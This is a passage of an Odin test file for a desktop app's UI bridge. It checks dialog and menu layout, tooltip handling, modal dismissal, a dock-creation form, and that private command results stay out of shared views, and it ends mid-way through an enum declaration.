		tr := ui_bridge_tree(&b)
		body := proof_find(tr, widget[1])
		start := proof_find(tr, "start", proof_find(tr, "actions", body))
		dialog := body
		for dialog != 0 && tr.nodes[dialog].kind != .Dialog do dialog = tr.nodes[dialog].parent
		box, shown := proof_box(&b, tr.nodes[dialog].id)
		if !testing.expectf(t, start != 0 && dialog != 0 && shown, "%s: Start in a dialog", widget[0]) do continue
		host := proof_id(tr, "host", dialog)
		testing.expectf(t, host != 0, "%s: the host is shown", widget[0])
		for i in 1 ..< u32(len(tr.nodes)) {
			at := i
			for at != 0 && at != dialog do at = tr.nodes[at].parent
			if at == 0 do continue
			r, ok := proof_box(&b, tr.nodes[i].id)
			if !ok || r.z <= 0 do continue
			testing.expectf(t, r.x >= box.x - 0.5 && r.x + r.z <= box.x + box.z + 0.5, "%s: %s %v within the dialog %v", widget[0], script_node_path(tr, i), r, box)
		}
		if strings.contains(b.tree_state.elisions[host].shown, "…") do elided += 1
	}
	testing.expect_value(t, elided, 2) // both hosts shortened
}

// A long context menu can use the space beside its row when neither end fits.
@(test)
bridge_menu_fit :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	clear(&s.pending_confirmations)
	s.open_sessions[0].pi_session_id = "saved"
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, "") do return
	row, _ := proof_box(&b, proof_id(ui_bridge_tree(&b), "session:4"))
	testing.expect(t, ui_bridge_pointer(&b, .Down, row.x + 6, row.y + 6, 1))
	for size in ([][2]f32{{20, 600}, {704, 600}, {360, 600}, {360, 320}}) {
		x, height := size.x, size.y
		b.tree_state.anchor = {x, height/2 - 24, 200, 48}
		proof_frame(t, &b, "context menu", width = 924, height = height)
		tr := ui_bridge_tree(&b)
		menu := proof_find(tr, "row_menu")
		if !testing.expect(t, menu != 0) do return
		id := tr.nodes[menu].id
		r, ok := proof_box(&b, id)
		scroll := b.tree_state.items[id].role == .Scroll
		testing.expectf(t, ok && r.y >= 0 && r.y + r.w <= height && scroll == (height == 320), "anchor %v: %v, scroll %v", size, r, scroll)
		if height == 600 {
			last, found := proof_box(&b, proof_id(tr, "close", menu))
			testing.expectf(t, found && (r.x >= x+200 || r.x+r.z <= x) && last.y + last.w <= r.y + r.w, "beside the trigger: menu %v, last %v", r, last)
		}
	}
}

@(test)
bundled_popup_first_frame :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	clear(&s.pending_confirmations)
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, "") do return
	for widget in ([]string{
		"palette", "picker", "fleet", "usage", "notifications", "edit_ui", "setup", "dry_dock", "project_search",
		"settings", "settings_tools", "settings_crew", "settings_mods", "settings_instructions", "shortcuts",
		"picker:new", "picker:chats", "picker:new_chat", "picker:open_folder", "picker:add_project", "picker:new_session",
		"picker:rename_project", "picker:choose", "picker:projects", "picker:new_session_flags",
	}) {
		s.focus_widget = widget
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		proof_popup(t, &b, widget)
		if widget == "picker:new_chat" {
			tr := ui_bridge_tree(&b)
			// Purpose and the folder's default instructions share one paragraph.
			launch := proof_find(tr, "chat_launch")
			i := proof_find(tr, "instructions", launch)
			if testing.expect(t, launch != 0 && i != 0 && .Wrap in tr.nodes[i].flags && b.tree_state.items[tr.nodes[i].id].owner != 0, "New Chat wrapped explanation") {
				text := uiir.str_get(tr, tr.nodes[i].text)
				testing.expect(t, strings.contains(text, "Outside your projects"), "New Chat purpose")
				testing.expect(t, strings.contains(text, "Chats folder") && strings.contains(text, "AGENTS.md") && strings.contains(text, "read-only by default"), "New Chat instructions")
			}
		}
		proof_focus(t, &b, &s, "")
	}
	tr := ui_bridge_tree(&b)
	r, shown := proof_box(&b, proof_id(tr, "search", proof_find(tr, "counts")))
	if !testing.expect(t, shown) do return
	ui_bridge_pointer(&b, .Move, r.x + r.z/2, r.y + r.w/2)
	testing.expect(t, ui_tree_tip_tick(&b.tree_state, time.tick_add(b.tree_state.tip_since, TIP_DELAY)))
	proof_popup(t, &b, "Quick switch tooltip")
}

// The pointer and the keyboard share one tip. Opening a menu retires its trigger's tip.
@(test)
desk_one_tooltip :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	clear(&s.pending_confirmations)
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, "") do return
	check :: proc(t: ^testing.T, b: ^UI_Host_Bridge, want: string, loc := #caller_location) {
		proof_frame(t, b, "one tooltip")
		tr := ui_bridge_tree(b)
		tips := make([dynamic]string, context.temp_allocator)
		for e in surface_registry.layers do if e.layer == .Tooltip {
			text := ""
			for &n in tr.nodes do if n.id == e.owner {text = uiir.str_get(tr, n.text); break}
			append(&tips, text)
		}
		testing.expectf(t, want == "" ? len(tips) == 0 : len(tips) == 1 && tips[0] == want, "tips %v, want %q", tips[:], want, loc = loc)
	}
	tr := ui_bridge_tree(&b)
	search := proof_id(tr, "search", proof_find(tr, "counts"))
	trigger := proof_id(tr, "new", proof_find(tr, "strip"))
	// Hover wins in either tree order, but only after the full delay.
	for pair in ([]struct {focus, hover: uiir.Node_Id, first, last: string}{
		{trigger, search, "New tab", "Quick switch · ⌘K"}, {search, trigger, "Quick switch · ⌘K", "New tab"},
	}) {
		ui_tree_focus(&b.tree_state, pair.focus)
		check(t, &b, "")
		ui_tree_focus(&b.tree_state, focus_next(pair.focus, true))
		testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .TAB}))
		check(t, &b, pair.first)
		r, _ := proof_box(&b, pair.hover)
		ui_bridge_pointer(&b, .Move, r.x + r.z/2, r.y + r.w/2)
		since := b.tree_state.tip_since
		testing.expect(t, !ui_tree_tip_tick(&b.tree_state, time.tick_add(since, TIP_DELAY - time.Millisecond)))
		check(t, &b, pair.first)
		testing.expect(t, ui_tree_tip_tick(&b.tree_state, time.tick_add(since, TIP_DELAY)))
		check(t, &b, pair.last)
	}
	testing.expect(t, proof_click(&b, trigger))
	check(t, &b, "")
	check(t, &b, "")
	for key in ([]sapp.Keycode{.DOWN, .UP}) do testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = key}))
	check(t, &b, "New shell tab ⌘T")
}

// Popovers must be reachable above the canvas, and yield to Escape and a click elsewhere.
@(test)
desk_popup_and_modal_input :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("deskinput")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	for esc in ([]bool{true, false}) {
		tree := ui_bridge_tree(&b)
		trigger := proof_id(tree, "new", proof_find(tree, "strip"))
		testing.expect(t, proof_click(&b, trigger))
		proof_popup(t, &b, "open new")
		tree = ui_bridge_tree(&b)
		button, _ := proof_box(&b, trigger)
		menu, shown := proof_box(&b, proof_id(tree, "new_menu"))
		testing.expectf(t, shown && menu.y >= button.y + button.w && menu.y < button.y + button.w + 12 && menu.x <= button.x && menu.x + menu.z >= button.x, "menu %v under + %v", menu, button)
		if esc {
			testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE}), "Escape dismisses the menu")
		} else {
			box, _ := surface_rect(7)
			ui_bridge_pointer(&b, .Down, box.x + 5, box.y + 5)
			ui_bridge_pointer(&b, .Up, box.x + 5, box.y + 5)
		}
		proof_frame(t, &b, "dismiss menu")
		testing.expect(t, proof_find(ui_bridge_tree(&b), "new_menu") == 0, "the popover closed")
	}
	// Unlike dismissal, choosing a new terminal must not send its first Enter to +.
	for keyboard in ([]bool{false, true}) {
		tree := ui_bridge_tree(&b)
		testing.expect(t, proof_click(&b, proof_id(tree, "new", proof_find(tree, "strip"))))
		proof_popup(t, &b, "new tab menu")
		if keyboard {
			testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ENTER}))
		} else {
			testing.expect(t, proof_click(&b, proof_id(ui_bridge_tree(&b), "new:claude")))
		}
		proof_frame(t, &b, "choose new tab")
		testing.expect(t, proof_find(ui_bridge_tree(&b), "new_menu") == 0 && b.tree_state.focused == 0, "new tab owns the keyboard")
	}
	// Switching providers (work to sidebar) dismisses the previous menu too.
	before := ui_bridge_tree(&b)
	testing.expect(t, proof_click(&b, proof_id(before, "new", proof_find(before, "strip"))))
	proof_popup(t, &b, "new before row")
	row, _ := proof_box(&b, proof_id(ui_bridge_tree(&b), "session:4"))
	testing.expect(t, ui_bridge_pointer(&b, .Down, row.x + 6, row.y + 6, 1))
	proof_popup(t, &b, "context menu")
	active := ui_bridge_tree(&b)
	choices, visible := proof_box(&b, proof_id(active, "row_menu"))
	testing.expectf(t, visible && choices.y >= row.y + row.w && choices.y < row.y + row.w + 12, "menu %v follows row %v", choices, row)
	testing.expect(t, proof_find(active, "new_menu") == 0, "only the row menu remains")
	ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE})
	proof_frame(t, &b, "dismiss row")
	testing.expect(t, b.tree_state.focused == proof_id(ui_bridge_tree(&b), "session:4"), "Escape returns focus to the row")
	for via_list in ([]bool{false, true}) {
		if via_list {
			testing.expect(t, proof_click(&b, proof_id(ui_bridge_tree(&b), "open_docks")))
			testing.expect(t, slice.contains(proof_opened[:], "left_tab:Docks:keep"), "open the Yard in the work area")
			s.layout.left_tab = .Docks
			proof_focus(t, &b, &s, "")
			testing.expect(t, b.tree_state.top_modal == 0, "the Yard itself is not a dialog")
		} else {
			box, _ := proof_box(&b, proof_id(ui_bridge_tree(&b), "open:picker"))
			testing.expect(t, ui_bridge_pointer(&b, .Down, box.x + 5, box.y + 5, 1))
			proof_popup(t, &b, "bridge menu")
			for layer in surface_registry.layers do testing.expect(t, layer.layer != .Tooltip, "Bridge menu leaves no stale row or tab tooltip")
			// Bridge actions no longer creates a dock. Dismiss it and use New….
			testing.expect(t, proof_find(ui_bridge_tree(&b), "open:dock") == 0)
			testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE}))
			proof_frame(t, &b, "dismiss bridge menu")
			testing.expect(t, proof_click(&b, proof_id(ui_bridge_tree(&b), "open:picker")))
			proof_focus(t, &b, &s, "picker:new")
		}
		tree := ui_bridge_tree(&b)
		trigger := via_list ? proof_id(tree, "new", proof_find(tree, "dry_docks")) : proof_id(tree, "dock", proof_find(tree, "new_menu"))
		before_focus := proof_ran("set_focus")
		testing.expect(t, proof_click(&b, trigger))
		if !via_list {
			testing.expect_value(t, proof_ran("set_focus"), before_focus + 1)
			proof_focus(t, &b, &s, "dry_dock")
		}
		proof_popup(t, &b, "dock form")
		tree = ui_bridge_tree(&b)
		form := proof_find(tree, "deckhand.dry_dock_create")
		// Step 1: name + manual Folders entry, then Step 2 Review -> Create.
		{
			name_id := proof_id(tree, "name", form)
			it := b.tree_state.items[name_id]
			testing.expect(t, form != 0 && it.owner != 0 && it.owner == b.tree_state.top_modal, "name is on top")
			proof_click(&b, name_id)
			testing.expect(t, b.tree_state.focused == name_id && name_id != 0, "name takes clicks")
			ui_bridge_text(&b, "test")
			proof_frame(t, &b, "edit name")
			proof_frame(t, &b, "edited name")
			tree = ui_bridge_tree(&b)
			form = proof_find(tree, "deckhand.dry_dock_create")
			folders_id := proof_id(tree, "folders", form)
			testing.expect(t, proof_click(&b, folders_id), "Folders tab takes clicks")
			proof_frame(t, &b, "folders tab")
			tree = ui_bridge_tree(&b)
			form = proof_find(tree, "deckhand.dry_dock_create")
			for pair in ([][2]string{{"folder_source", "/tmp/test"}, {"folder_alias", "test"}, {"folder_branch", "main"}}) {
				id := proof_id(tree, pair[0], form)
				it = b.tree_state.items[id]
				testing.expectf(t, form != 0 && it.owner != 0 && it.owner == b.tree_state.top_modal, "%s is on top", pair[0])
				proof_click(&b, id)
				testing.expectf(t, b.tree_state.focused == id && id != 0, "%s takes clicks", pair[0])
				ui_bridge_text(&b, pair[1])
				proof_frame(t, &b, "edit")
				proof_frame(t, &b, "edited")
				tree = ui_bridge_tree(&b)
				form = proof_find(tree, "deckhand.dry_dock_create")
			}
			testing.expect(t, proof_click(&b, proof_id(tree, "add_row", form)), "Add folder takes clicks")
			proof_frame(t, &b, "added row")
			tree = ui_bridge_tree(&b)
			form = proof_find(tree, "deckhand.dry_dock_create")
			testing.expect(t, proof_click(&b, proof_id(tree, "review", form)), "Review setup takes clicks")
			proof_frame(t, &b, "review step")
			tree = ui_bridge_tree(&b)
			form = proof_find(tree, "deckhand.dry_dock_create")
			create_id := proof_id(tree, "create", form)
			it = b.tree_state.items[create_id]
			testing.expect(t, form != 0 && it.owner != 0 && it.owner == b.tree_state.top_modal, "create is on top")
			testing.expect(t, proof_click(&b, create_id), "Create takes clicks")
		}
		if via_list {
			proof_frame(t, &b, "after create")
			tree = ui_bridge_tree(&b)
			if dlg := proof_find(tree, "dialog"); dlg != 0 {
				// Escape closes a modal dialog even when no control inside it has focus.
				b.tree_state.focused = 0
				testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE}), "Escape dismisses unfocused modal dialog")
				proof_frame(t, &b, "after escape modal")
				testing.expect(t, proof_find(ui_bridge_tree(&b), "dialog") == 0, "modal dialog closed on Escape")
			}
		} else {
			// Reopen and verify Escape from a focused field dismisses the modal.
			proof_focus(t, &b, &s, "dry_dock")
			proof_frame(t, &b, "reopen dock")
			tree = ui_bridge_tree(&b)
			form = proof_find(tree, "deckhand.dry_dock_create")
			name := proof_id(tree, "name", form)
			proof_click(&b, name)
			testing.expect_value(t, b.tree_state.focused, name)
			before_esc := proof_ran("set_focus")
			testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE}))
			testing.expect_value(t, proof_ran("set_focus"), before_esc + 1)
			proof_focus(t, &b, &s, "")
		}
		proof_frame(t, &b, "close form")
	}
}

// Edit UI copies of bundled components keep full popover menu behavior, read private window replies
// (app_declared), and dispatch commands cleanly.
@(test)
desk_menu_in_editable_copy :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("deskcopy", {"overrides/deckhand.work.lua", #load("../ui/deckhand/components/work.lua", string)})
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	run_app :: proc(cmd: core.Command) -> core.Result {
		if c, ok := cmd.(core.App_Declared); ok {
			return {ok = true, data = fmt.tprintf(`{{"session":%d,"apps":[]}}`, c.session)}
		}
		return proof_run(cmd)
	}
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = run_app})
	if !testing.expectf(t, ok, "loads: %v", b.host.diags[:]) do return
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "open")
	proof_frame(t, &b, "open settled")
	tree := ui_bridge_tree(&b)
	testing.expect(t, proof_click(&b, proof_id(tree, "new", proof_find(tree, "strip"))))
	proof_frame(t, &b, "copied menu")
	proof_frame(t, &b, "copied menu settled")
	tree = ui_bridge_tree(&b)
	menu := proof_find(tree, "new_menu")
	if !testing.expect(t, menu != 0 && tree.providers[tree.nodes[menu].provider].trust == .User, "a real user override") do return
	end := proof_id(tree, "new:app", menu)
	_, found := proof_box(&b, end)
	testing.expect(t, found, "new:app item is laid out in the popover menu")
	testing.expect_value(t, b.tree_state.items[end].owner, tree.nodes[menu].id)
	testing.expect(t, proof_click(&b, end))
	ui_bridge_sync_views(&b, &s)
	proof_popup(t, &b, "app field")
	testing.expect(t, proof_find(ui_bridge_tree(&b), "app_form") != 0)
}

@(test)
ui_bridge_private_results :: proc(t: ^testing.T) {
	context.allocator = core.tk_state(t)
	if !proof_setup(t) do return
	s := proof_state()
	s.settings.harness_flags[.Pi] = "--example"
	{
		view := s
		view.settings.harness_flags[.Pi] = "--model ollama/qwen2.5:7b:high"
		view.settings.harness_flags[.Codex] = "--model obsolete --no-such-flag"
		for tc in ([]struct {focus: string, tab: core.Left_Tab, visible: bool}{
			{"", .Sessions, false}, {"settings", .Sessions, true}, {"settings:pi_default_flags", .Sessions, true},
			{"", .Project_Settings, true}, {"palette", .Files, false},
		}) {
			view.focus_widget, view.layout.left_tab = tc.focus, tc.tab
			win := ui_bridge_window_json(&view)
			testing.expect_value(t, strings.contains(win, `"flag_defaults":`), tc.visible)
			if tc.visible {
				testing.expect(t, strings.contains(win, `"pi":{"model":"ollama/qwen2.5:7b","thinking":"high"}`))
				testing.expect(t, strings.contains(win, `"codex":{"model":"","thinking":""}`), "invalid saved defaults do not launch")
			}
		}
	}
	q := core.Action_Item{id = "q", title = "Choose", status = .Answered_Pending, rev = 4, answer_text = "Later"}
	q.answer_selected = make([dynamic]int, context.temp_allocator)
	append(&q.answer_selected, 1)
	pi := &s.open_sessions[1].tabs[0]
	pi.action_items = make([dynamic]core.Action_Item, context.temp_allocator)
	append(&pi.action_items, q)
	dir := proof_data_dir("privateviews", {"components/badge.lua", `deck.ui.extend("workspace.inspector", "user.badge")
return ui.component{id = "user.badge", select = function(v) return {has_win = v.window ~= nil} end,
 render = function(p) return ui.row{key = "row", ui.badge{key = p.has_win and "user_win" or "no_win", "user"}} end}`})
	defer proof_rm(dir)
	proof_mod_on, proof_mod_caps = true, {.Display}
	defer {proof_mod_on, proof_mod_caps = false, {}}
	b: UI_Host_Bridge
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, mods_of = proof_mods, run = proc(cmd: core.Command) -> core.Result {
		if _, pair := cmd.(core.Web_Pair); pair do return {ok = true, data = `{"code":"example","until":4102444800}`}
		return {ok = true, data = `{"sample":42}`}
	}})
	defer ui_bridge_destroy(&b)
	if !testing.expect(t, ok) do return
	ui_bridge_sync_views(&b, &s)
	for field in ([]string{`"queued_answers":{"7:q:4":`, `"text":"Later"`, `"selected":[1]`}) {
		testing.expectf(t, strings.contains(b.host.views["window"].json, field), "queued reply: %s", field)
	}
	testing.expect(t, !strings.contains(b.host.views["agents"].json, "Later"), "no private answer in shared selectors")
	for id, i in ([]string{"atlas_overview", "proposal_list", "web_pair"}) {
		ran, err := ui_bridge_dispatch(&b, {route = .Command, kind = .Core, trust = .Bundled, event = .Press, action_id = id, args = `{}`})
		testing.expectf(t, ran, "%s: %s", id, err)
		ui_bridge_sync_views(&b, &s)
		tree := ui_bridge_tree(&b)
		testing.expect(t, tree != nil && proof_find(tree, "acme_send") != 0 && proof_find(tree, "user_win") != 0 && proof_find(tree, "leak") == 0)
		win := b.host.views["window"].json
		testing.expect(t, strings.contains(win, `"last_result":{`) && strings.contains(win, fmt.tprintf(`"command":"%s"`, id)) && strings.contains(win, i == 2 ? `"code":"example"` : `"data":{"sample":42}`) && strings.contains(win, fmt.tprintf(`"seq":%d`, i+1)))
		testing.expect(t, strings.contains(win, `"default_flags":{`) && strings.contains(win, "--example"))
	}
	s.live.web.pairing = 4102444800
	ui_bridge_sync_views(&b, &s)
	s.live.web.pairing = 0
	ui_bridge_sync_views(&b, &s)
	testing.expect(t, !strings.contains(b.host.views["window"].json, `"last_result"`), "consuming the code clears it")
	// The bundled selector reads window.last_result as p.reply, including a
	// refusal's data. Only that private view can carry the one-start retry.
	{
		core.tk_home(t, dir)
		core.tk_env(t, "HOME", dir)
		core.tk_env(t, "DECKHAND_CLAUDE_CMD", "exit 1")
		project := core.tk_dir(t, "private-start")
		core.tk_shell_session(project)
		b.cfg.run = proc(cmd: core.Command) -> core.Result {return core.run_command(cmd, {kind = .UI})}
		choice := fmt.tprintf(`{{"v":1,"choices":[{{"workspace":%q,"harness":"claude","account":"/missing-account"}}]}}`, project)
		for code, i in ([]string{"project_account_unavailable", "project_harness_unreadable"}) {
			testing.expect(t, core.tk_write(fmt.tprintf("%s/project-harnesses.json", dir), i == 0 ? choice : "{"))
			ran, why := ui_bridge_dispatch(&b, {route = .Command, kind = .Core, trust = .Bundled, event = .Press, action_id = "new_claude_tab", args = `{"session":10,"harness":"claude"}`})
			testing.expect(t, !ran && why != "")
			ui_bridge_sync_views(&b, &s)
			win := b.host.views["window"].json
			testing.expect_value(t, core.json_path(win, "last_result.command"), "new_claude_tab")
			testing.expect_value(t, core.json_path(win, "last_result.ok"), "false")
			testing.expect_value(t, core.json_path(win, "last_result.data.code"), code)
			testing.expect_value(t, core.json_path(win, "last_result.data.project_id"), "1")
			testing.expect_value(t, core.json_path(win, "last_result.data.harness"), "claude")
			testing.expect_value(t, core.json_path(win, "last_result.data.retry.session"), i == 0 ? "<missing>" : "10")
			testing.expect_value(t, core.json_path(win, "last_result.data.retry.command.session"), i == 0 ? "<missing>" : "10")
			testing.expect_value(t, core.json_path(win, "last_result.data.retry.command.use_default_for_now"), i == 0 ? "<missing>" : "true")
		}
		for sel in core.UI_VIEW_SELECTORS {
			view, _ := core.ui_view_json(&core.state, sel, {web = true, platform = "web"})
			testing.expect(t, !strings.contains(view, `"retry"`), sel)
		}
	}
	prev := ui_bridge_live
	ui_bridge_live = &b
	defer ui_bridge_live = prev
	b.query_request, b.query_type, b.query_sock = 13, "skill_verify", rawptr(client.sock)
	for request in ([]u64{11, 13}) {
		ui_bridge_finished(core.Finished_Event{request_id = request, private = true, result = {ok = true, data = `{"ready":true}`}})
		ui_bridge_sync_views(&b, &s)
		testing.expect_value(t, strings.contains(b.host.views["window"].json, `"ready":true`), request == 13)
	}
}

// An attached window must return from its very first gather: catalog_observed
// takes the catalog mutex itself, so calling it under the catalog lock deadlocks.
@(test)
ui_window_store_snapshot :: proc(t: ^testing.T) {
	context.allocator = core.tk_state(t)
	if !proof_setup(t) do return
	dir := core.tk_dir(t, "ui-window")
	core.tk_env(t, "HOME", dir)
	core.tk_home(t, dir)
	project := fmt.tprintf("%s/demo", dir)
	os.make_directory(project)
	core.tk_shell_session(project)
	core.tk_write(fmt.tprintf("%s/readme.txt", project), "first line\nsecond: marker\n")
	fc: Tk_Fake_Client
	tk_fake_client(t, &fc)
	defer tk_fake_client_done(&fc)
	b: UI_Host_Bridge
	old := ui_bridge_live
	ui_bridge_live = &b
	defer ui_bridge_live = old
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR})
	defer ui_bridge_destroy(&b)
	if !testing.expect(t, ok) do return
	ui_bridge_sync_views(&b, state)
	testing.expect(t, strings.contains(b.host.views["attention"].json, `"pending_proposals":`))
	testing.expect(t, strings.contains(b.host.views["settings"].json, `"harnesses":[{`))
	args := make(json.Object, context.temp_allocator)
	args["text"] = json.String("marker")
	testing.expect_value(t, ui_bridge_native(&b, "search_project", args), "")
	ui_bridge_search_step(&b.search)
	ui_bridge_sync_views(&b, state)
	testing.expect(t, strings.contains(b.host.views["files"].json, `"line":2`) && strings.contains(b.host.views["files"].json, "second: marker"))
	// Atlas details are requested on opening it, not by the sidebar badge.
	state.focus_widget = "atlas"
	state.version += 1
	ui_bridge_sync_views(&b, state)
	testing.expect(t, strings.contains(b.host.views["atlas"].json, `"gathered":true`))
	for id in ([]string{"new_session_flags", "new_claude_tab_flags", "new_codex_tab_flags", "new_agy_tab_flags", "new_copilot_tab_flags", "peek_next_needing_you", "search_project", "goto_symbol", "files_reveal_active"}) do testing.expectf(t, action_by_id(id) != nil, "action: %s", id)
}

@(test)
job_form_modal_keys :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("jobkeys")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	// A large owner list must not push the job name's hit target outside the form.
	for i in 2 ..= 1575 {
		label := fmt.tprintf("workspace-%d", i)
		append(&s.projects, core.Project{id = u64(i), label = label, name = label, cwd = fmt.tprintf("/tmp/%s", label)})
	}
	s.layout.left_tab = .All_Jobs
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	prev, tab := ui_bridge_live, state.layout.left_tab
	defer ui_bridge_live, state.layout.left_tab = prev, tab
	ui_bridge_live, state.layout.left_tab = &b, .All_Jobs
	tree := ui_bridge_tree(&b)
	testing.expect(t, proof_click(&b, proof_id(tree, "new", proof_find(tree, "deckhand.job_sheet"))))
	ui_bridge_sync_views(&b, &s)
	proof_popup(t, &b, "new job")
	for key in ([]sapp.Keycode{.K, .J}) {
		e := sapp.Event{type = .KEY_DOWN, key_code = key, modifiers = sapp.MODIFIER_SUPER}
		testing.expectf(t, ui_bridge_live_event(&e), "job sheet consumes command %v", key)
	}
	field := proof_id(ui_bridge_tree(&b), "name", proof_find(ui_bridge_tree(&b), "form"))
	testing.expect(t, field != 0 && b.tree_state.focused == field, "job name receives initial focus")
	box, _ := proof_box(&b, b.tree_state.top_modal)
	r, visible := proof_box(&b, field)
	testing.expectf(t, visible && r.x >= box.x && r.x + r.z <= box.x + box.z, "job name %v inside form %v", r, box)
	list, shown := proof_box(&b, proof_id(ui_bridge_tree(&b), "jobs", proof_find(ui_bridge_tree(&b), "all_jobs")))
	prompt, editable := proof_box(&b, proof_id(ui_bridge_tree(&b), "prompt", proof_find(ui_bridge_tree(&b), "form")))
	testing.expectf(t, shown && box.x >= list.x + list.z - 1, "editor %v occupies the detail pane, not the jobs list %v", box, list)
	testing.expectf(t, editable && prompt.w >= px(240), "multiline prompt has room for extended editing: %v", prompt)
	ui_tree_focus(&b.tree_state, 0)
	proof_click(&b, field) // field focus moves on pointer down, not button release
	testing.expect(t, field != 0 && b.tree_state.focused == field, "the inline editor receives pointer events")
	seq := b.result_seq
	for ch in "Check" {
		testing.expect(t, proof_ev(.CHAR, ch = ch))
		proof_frame(t, &b, "edited")
		ui_bridge_drain(&b)
	}
	testing.expect_value(t, b.result_seq, seq)
	b.job_validate_at._nsec -= i64(200 * time.Millisecond)
	testing.expect(t, job_form_validation_due(&b), "validation requests a frame even when idle")
	ui_bridge_sync_views(&b, &s)
	testing.expect(t, b.result_seq == seq + 1 && strings.contains(b.result_json, "job_form_validate"), "one validation after the burst")
	proof_frame(t, &b, "dirty")
	defer toast_clear() // release this test's warning before another test shows a toast
	testing.expect(t, window_only_quit(core.Quit{}), "quit warns before dropping a job draft")
	testing.expect(t, !app_closing())
}

// All jobs' editor is a modal drawn in place of the details pane, with no scrim: the jobs list and
// the Bridge beside it look live. A press there, with any button, must reach the form (a clean one
// closes, a dirty one asks to discard), never vanish: a press that did nothing read as a frozen
// window.
@(test)
job_form_inline_outside_press :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("joboutside")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	s.layout.left_tab = .All_Jobs
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	prev, tab := ui_bridge_live, state.layout.left_tab
	defer ui_bridge_live, state.layout.left_tab = prev, tab
	ui_bridge_live, state.layout.left_tab = &b, .All_Jobs
	open := proc(t: ^testing.T, b: ^UI_Host_Bridge, s: ^core.State) -> bool {
		tree := ui_bridge_tree(b)
		testing.expect(t, proof_click(b, proof_id(tree, "new", proof_find(tree, "deckhand.job_sheet"))))
		ui_bridge_sync_views(b, s)
		proof_frame(t, b, "open")
		proof_frame(t, b, "open")
		return proof_find(ui_bridge_tree(b), "form") != 0 && b.tree_state.top_modal != 0
	}
	// the jobs list's centre: outside the form, inside the window
	outside := proc(t: ^testing.T, b: ^UI_Host_Bridge, s: ^core.State, button: int) {
		list, shown := proof_box(b, proof_id(ui_bridge_tree(b), "jobs", proof_find(ui_bridge_tree(b), "all_jobs")))
		testing.expect(t, shown, "the jobs list is laid out beside the form")
		form, _ := proof_box(b, b.tree_state.top_modal)
		x, y := list.x + list.z / 2, list.y + list.w / 2
		testing.expectf(t, x < form.x, "the press %v,%v is outside the form %v", x, y, form)
		ui_bridge_pointer(b, .Down, x, y, button)
		ui_bridge_pointer(b, .Up, x, y, button)
		ui_bridge_sync_views(b, s)
		proof_frame(t, b, "outside")
		proof_frame(t, b, "outside")
	}
	for button in 0 ..= 2 { // left, right, middle
		if !testing.expectf(t, open(t, &b, &s), "button %d: New job opens the in-place form", button) do return
		outside(t, &b, &s, button)
		testing.expectf(t, proof_find(ui_bridge_tree(&b), "form") == 0 && b.tree_state.top_modal == 0, "button %d: a press outside closes a clean form", button)
		if !testing.expectf(t, open(t, &b, &s), "button %d: New job opens again", button) do return
		field := proof_id(ui_bridge_tree(&b), "name", proof_find(ui_bridge_tree(&b), "form"))
		proof_click(&b, field)
		for ch in "Check" do testing.expect(t, proof_ev(.CHAR, ch = ch))
		proof_frame(t, &b, "edited")
		outside(t, &b, &s, button)
		tree := ui_bridge_tree(&b)
		discard := proof_id(tree, "discard", proof_find(tree, "confirm"))
		testing.expectf(t, proof_find(tree, "form") != 0, "button %d: a dirty form stays open", button)
		if !testing.expectf(t, discard != 0, "button %d: and asks to discard the changes", button) do return
		proof_click(&b, discard)
		ui_bridge_sync_views(&b, &s)
		proof_frame(t, &b, "discarded")
		proof_frame(t, &b, "discarded")
		testing.expectf(t, proof_find(ui_bridge_tree(&b), "form") == 0, "button %d: Discard closes it", button)
	}
}

// ---- All jobs' form in place: every short sequence of what the user can do around it ----

@(private = "file")
Seq_Step :: enum u8 {
	Type, // a character in its Name
	Row, // a press on the other job's row in the list
	Back, // the list's ←
	New_Button, // the list's New job
	Menu_New, // New job from the menu bar or ⌘K (action_run job_new)
	Focus_New, // the user's set_focus jobs:new (the palette's New job row)
	Project_New, // a project's ⋯ › New job for this project…
	Menu_Action, // another menu item (action_run show_jobs)
	Reload, // an appearance change: the UI package reloads live
	Esc,
